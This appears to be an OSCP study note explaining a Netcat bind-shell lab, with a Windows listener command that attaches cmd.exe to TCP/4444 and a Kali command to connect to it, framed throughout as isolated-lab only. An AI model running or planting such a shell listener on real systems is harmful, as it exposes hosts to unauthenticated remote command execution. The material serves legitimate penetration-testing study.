---
title: "Bind Shell — OSCP Study Summary"
clip: pwk-016
tags:
  - oscp/pwk-video
  - oscp/bind-shell
---
# Bind Shell — OSCP Study Summary

[← Netcat Command Execution](015%20-%20Netcat%20Command%20Execution%20%E2%80%94%20OSCP%20Study%20Summary.md) · [↑ Summary index](README.md) · [Docs home](../README.md) · [Reverse Shell →](017%20-%20Reverse%20Shell%20%E2%80%94%20OSCP%20Study%20Summary.md)

**Search tags:** #oscp/clip/pwk-016 #oscp/bind-shell

## Contents

- [Summary](#summary)
- [Interpretation](#interpretation)
- [Exam workflow](#exam-workflow)
- [Commands](#commands)
- [References](#references)

## Summary

- In the bind-shell lab, Bob's Windows host listens on TCP/4444 with `cmd.exe` attached, then Alice's Kali host connects to that address and receives the prompt.
- In a bind shell, the target host listens on the port and the operator connects to that host; the shell runs with the target-side Netcat process's privileges.
- The target's inbound route and firewall must allow the connection. The listener exposes unauthenticated command execution, so the clip's `-e cmd.exe` example is isolated-lab only.

## Interpretation

- The Windows host owns TCP/4444 because it runs the listener; Kali is the client that initiates the connection.
- `-e cmd.exe` attaches a command interpreter to the socket. Anyone able to reach the listener may obtain that prompt; the connection is not encrypted or authenticated.
- A successful connection and Windows prompt confirm command interaction, not elevated privilege. Verify the account and system before interpreting the result.

## Exam workflow

1. **In an isolated authorized Windows lab only, start the target-side listener:**

   ```cmd
   nc -nlvp 4444 -e cmd.exe
   ```

The target listens on TCP/4444 and attaches `cmd.exe`. `-e` provides remote command execution and is dangerous; the Netcat build must support it.

2. **From the authorized Kali client, connect to the target:**

   ```bash
   nc -nv 192.0.2.10 4444
   ```

Replace the documentation IP with the controlled lab host. `-n` skips name lookups; `-v` reports connection status. The client does not open the listening port.

3. **Verify the returned prompt and identity.** Run `whoami` and `hostname`; use the output to establish which account and host the shell controls.

4. **Close the session and stop the listener.** Do not expose this service to the public Internet or a shared network.

## Commands
**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

### Windows target-side listener — isolated lab only

```cmd
nc -nlvp 4444 -e cmd.exe
```

`-l` listens, `-p 4444` selects the port, `-v` prints connection status, `-n` skips name lookups, and `-e cmd.exe` attaches the command prompt. `-e` is implementation-specific and exposes remote command execution without authentication.

### Kali client — isolated lab only

```bash
nc -nv 192.0.2.10 4444
```

Replace the documentation IP with the controlled target. A connected Windows prompt confirms the lab flow. Netcat shell execution is not named by the current Exam Guide; do not assume this command is permitted in the exam.


## References

- [Current OSCP+ Exam Guide](https://help.offsec.com/hc/en-us/articles/360040165632-OSCP-Exam-Guide)

[← Netcat Command Execution](015%20-%20Netcat%20Command%20Execution%20%E2%80%94%20OSCP%20Study%20Summary.md) · [↑ Summary index](README.md) · [Docs home](../README.md) · [Reverse Shell →](017%20-%20Reverse%20Shell%20%E2%80%94%20OSCP%20Study%20Summary.md)
